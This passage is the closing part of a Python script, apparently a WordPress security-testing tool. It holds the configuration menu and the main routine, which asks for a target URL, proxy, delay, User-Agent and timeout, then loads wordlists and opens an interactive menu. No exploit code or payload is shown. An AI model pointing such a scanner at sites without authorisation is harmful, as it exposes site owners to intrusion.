                        print(f"{Fore.GREEN}[+] Output directory changed to: {new_dir}{Style.RESET_ALL}")
                    except Exception as e:
                        print(f"{Fore.RED}[!] Error creating directory: {str(e)[:50]}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Directory path is required{Style.RESET_ALL}")
            
            elif choice == '5':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Configuration cancelled{Style.RESET_ALL}")

def main():
    """Main function"""
    # Banner
    print(f"{Fore.CYAN}")
    print("╔══════════════════════════════════════════════════════════════════════════════╗")
    print("║              WORDPRESS SECURITY TESTER v3.5                                 ║")
    print("║               Advanced Security Assessment Tool                             ║")
    print("║                    Created by: @silent_mimi                                 ║")
    print("║                    Telegram: @silent_mimi                                   ║")
    print("╚══════════════════════════════════════════════════════════════════════════════╝")
    print(Style.RESET_ALL)
    
    # Get target URL
    target_url = input(f"\n{Fore.WHITE}Enter WordPress site URL (e.g., https://example.com): {Style.RESET_ALL}").strip()
    
    if not target_url:
        print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
        return
    
    # Add protocol if missing
    if not target_url.startswith(('http://', 'https://')):
        print(f"{Fore.YELLOW}[!] Protocol not specified, using http://{Style.RESET_ALL}")
        target_url = 'http://' + target_url
    
    # Proxy configuration
    use_proxy = input(f"{Fore.WHITE}Use proxy? (y/n, default n): {Style.RESET_ALL}").strip().lower()
    proxies = None
    
    if use_proxy in ['y', 'yes']:
        proxy_url = input(f"{Fore.WHITE}Enter proxy (e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
        if proxy_url:
            proxies = {
                'http': proxy_url,
                'https': proxy_url
            }
            print(f"{Fore.GREEN}[+] Proxy configured: {proxy_url}{Style.RESET_ALL}")
    
    # Request delay
    use_delay = input(f"{Fore.WHITE}Add delay between requests? (y/n, default n): {Style.RESET_ALL}").strip().lower()
    delay = 0
    
    if use_delay in ['y', 'yes']:
        try:
            delay = float(input(f"{Fore.WHITE}Enter delay in seconds (e.g., 0.5): {Style.RESET_ALL}").strip())
            if delay < 0 or delay > 5:
                print(f"{Fore.RED}[!] Delay must be between 0 and 5 seconds, using 0{Style.RESET_ALL}")
                delay = 0
            else:
                print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
        except:
            print(f"{Fore.RED}[!] Invalid delay, using 0{Style.RESET_ALL}")
            delay = 0
    
    # User agent
    custom_ua = input(f"{Fore.WHITE}Use custom User-Agent? (y/n, default n): {Style.RESET_ALL}").strip().lower()
    user_agent = None
    
    if custom_ua in ['y', 'yes']:
        user_agent = input(f"{Fore.WHITE}Enter User-Agent (or Enter for default): {Style.RESET_ALL}").strip()
        if user_agent:
            print(f"{Fore.GREEN}[+] Custom User-Agent set{Style.RESET_ALL}")
    
    # Timeout
    custom_timeout = input(f"{Fore.WHITE}Set custom timeout? (y/n, default n): {Style.RESET_ALL}").strip().lower()
    timeout = 15
    
    if custom_timeout in ['y', 'yes']:
        try:
            timeout = int(input(f"{Fore.WHITE}Enter timeout in seconds (1-60, default 15): {Style.RESET_ALL}").strip())
            if timeout < 1 or timeout > 60:
                print(f"{Fore.RED}[!] Timeout must be between 1-60 seconds, using 15{Style.RESET_ALL}")
                timeout = 15
            else:
                print(f"{Fore.GREEN}[+] Timeout set to: {timeout}s{Style.RESET_ALL}")
        except:
            print(f"{Fore.RED}[!] Invalid timeout, using 15{Style.RESET_ALL}")
            timeout = 15
    
    # Create tester instance
    tester = WordPressSecurityTester(
        base_url=target_url,
        proxies=proxies,
        user_agent=user_agent,
        delay=delay,
        timeout=timeout
    )
    
    # Load wordlists
    print(f"\n{Fore.YELLOW}[*] Loading wordlists...{Style.RESET_ALL}")
    tester.load_wordlists()
    
    # Show interactive menu
    tester.interactive_menu()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Program interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Unexpected error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()
        sys.exit(1)